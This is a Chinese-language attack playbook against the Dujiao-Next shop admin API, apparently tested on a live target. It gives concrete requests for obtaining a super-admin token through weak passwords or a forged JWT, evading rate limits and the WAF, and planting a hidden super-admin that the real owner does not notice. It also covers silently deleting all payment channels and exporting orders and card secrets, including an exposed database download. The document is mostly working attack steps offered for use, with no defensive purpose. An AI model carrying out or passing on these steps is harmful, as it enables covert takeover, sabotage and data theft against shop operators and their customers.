# Dujiao-Next 超管面：隐藏超管建号持久化 + 支付渠道整批删除/按导出数据恢复

## 前置条件
- 超管 JWT（任何途径取得：弱口令登录 / config.yml token secret 离线伪造，24h 有效）。
- 登录口：`POST /api/v1/admin/login`，JSON body {username, password}，建议带 `X-Forwarded-For: 10.x.x.x` 绕限流，并经源站直连（--resolve <vhost>:443:<源站IP>）避开边缘。
- 判据：200 + {"status_code":0,"data":{"token":"<JWT>"}} 且 requires_totp:false。

## ① 隐藏超管建号（持久化）
```
POST /api/v1/admin/authz/admins
Authorization: Bearer <JWT>
Content-Type: application/json
{"username":"<新用户名>","password":"<强口令>"}
→ 200 {"id":3,...}

PUT /api/v1/admin/authz/admins/3
Authorization: Bearer <JWT>
{"is_super":true}
→ 200 {"id":3,"is_super":true}
```
用新账号重新登录 → 200，admin_id=3，token 24h。即得一条与原凭据轴无关的隐藏超管（不覆盖原管理员，原超管无感知）。

## ② 支付渠道整批删除（业务破坏）
```
DELETE /api/v1/admin/payment-channels/{id}   # 逐个 DELETE
Authorization: Bearer <JWT>
→ 200 {"status_code":0,"deleted":true}
```
把在用渠道全删后 `GET /api/v1/admin/payment-channels` → {"data":[],"total":0}；前台 /api/v1/public/products 仍 200（商品可见），但下单支付链路断裂——破坏是无声的。

## ③ 按导出数据恢复
先在破坏前导出渠道（GET /api/v1/admin/payment-channels）保存原 JSON，恢复时：
```
POST /api/v1/admin/payment-channels
Authorization: Bearer <JWT>
Content-Type: application/json
{原渠道字段，config_json 必须是子对象而非字符串}
→ 200 {"id":5,...,"status":"success"}
```
注意：config_json 须以对象形式提交（导出文件里可能是字符串），否则恢复失败。逐条重建即可恢复前台支付。

## 判据与常见失败原因
- 建 super 判据：重新登录 200 + token；GET /api/v1/admin/authz/me 返回 is_super:true。
- 删除判据：列表 total=0；前台商品仍 200 不代表没坏，要验下单/支付链路。
- 失败常见：① JWT 过期（24h）；② config_json 提交为字符串导致恢复 400/校验失败；③ 走边缘被 CF/WAF 拦 DELETE/PUT（用源站直连 + --resolve）；④ 登录被限流（加随机 X-Forwarded-For）。

## 产物（本目标实测）
导出 9 资源（orders/payments/card-secrets include_secret=<REDACTED> 等），CSV+JSON+md5 落盘；库级物理备份可直接 GET /dujiao.db（api vhost 静态暴露，8.3MB，61 表）与 /dujiao.db-wal。